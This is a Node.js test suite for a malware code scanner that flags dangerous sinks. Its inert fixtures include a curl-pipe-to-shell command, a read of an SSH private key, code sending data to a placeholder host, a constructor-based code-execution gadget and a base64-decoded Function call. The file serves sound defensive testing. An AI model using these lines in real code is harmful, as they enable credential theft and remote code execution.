/**
 * The code scanner (lib/code-scan.js): it finds the dangerous SINKS malware uses, so the model only has to judge
 * them, not find them. These tests build small inert fixtures in a temp folder and assert the scanner flags the
 * risky lines (including code-execution reached without the words eval/Function) and does not drown clean code.
 */
import { describe, it, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanCode, describeScan } from "../lib/code-scan.js";

let dir;
const write = (rel, text) => {
  const p = path.join(dir, rel);
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, text);
};
const rules = (folder) => new Set(scanCode(folder).hits.map((h) => h.rule));

describe("code-scan", () => {
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), "code-scan-")); });
  afterEach(() => { fs.rmSync(dir, { recursive: true, force: true }); });

  it("reports a missing folder instead of throwing", () => {
    const r = scanCode(path.join(dir, "nope"));
    assert.equal(r.ok, false);
    assert.match(describeScan(r), /COULD NOT RUN/);
  });

  it("flags running a string as code", () => {
    write("a.js", "const x = eval(userInput);\n");
    assert.ok(rules(dir).has("runs-code-from-string"));
  });

  it("flags code execution reached WITHOUT the words eval/Function (constructor gadget)", () => {
    write("b.js", "const C = ({}).constructor.constructor;\nmodule.exports = (s) => C('ctx', s);\n");
    const got = rules(dir);
    assert.ok(got.has("code-exec-gadget"), "constructor.constructor must be caught");
    assert.ok(!got.has("runs-code-from-string"), "it does not contain eval/Function literally");
  });

  it("flags running a shell and curl-pipe-to-shell", () => {
    write("c.js", "require('child_process').exec(cmd);\n");
    write("d.sh", "curl -s http://x.invalid/s.sh | sh\n");
    const got = rules(dir);
    assert.ok(got.has("runs-shell"));
    assert.ok(got.has("pipe-to-shell"));
  });

  it("flags reading secrets and sending data out", () => {
    write("e.py", "open(os.path.expanduser('~/.ssh/id_rsa')).read()\n");
    write("f.py", "urllib.request.urlopen('http://x.invalid', data=body)\n");
    const got = rules(dir);
    assert.ok(got.has("reads-secrets"));
    assert.ok(got.has("sends-data-out"));
  });

  it("flags a base64 decode as a lead but leaves plain code unflagged", () => {
    write("payload.js", "new Function(Buffer.from(s, 'base64').toString())();\n");
    write("clean.js", "function add(a, b) { return a + b; }\nmodule.exports = { add };\n");
    const hits = scanCode(dir).hits;
    assert.ok(hits.some((h) => h.file === "payload.js"));
    assert.ok(!hits.some((h) => h.file === "clean.js"), "ordinary safe code is not flagged");
  });

  it("skips node_modules and non-code files", () => {
    write("node_modules/evil/i.js", "eval(x);\n");
    write("notes.txt", "eval(x) is dangerous\n");
    assert.equal(scanCode(dir).hits.length, 0);
  });

  it("describeScan lists each hit with file, line and a why", () => {
    write("g.js", "os.system(cmd)\n");
    const text = describeScan(scanCode(dir));
    assert.match(text, /g\.js:1/);
    assert.match(text, /runs a shell/);
    assert.match(text, /LEAD, not proof/);
  });
});
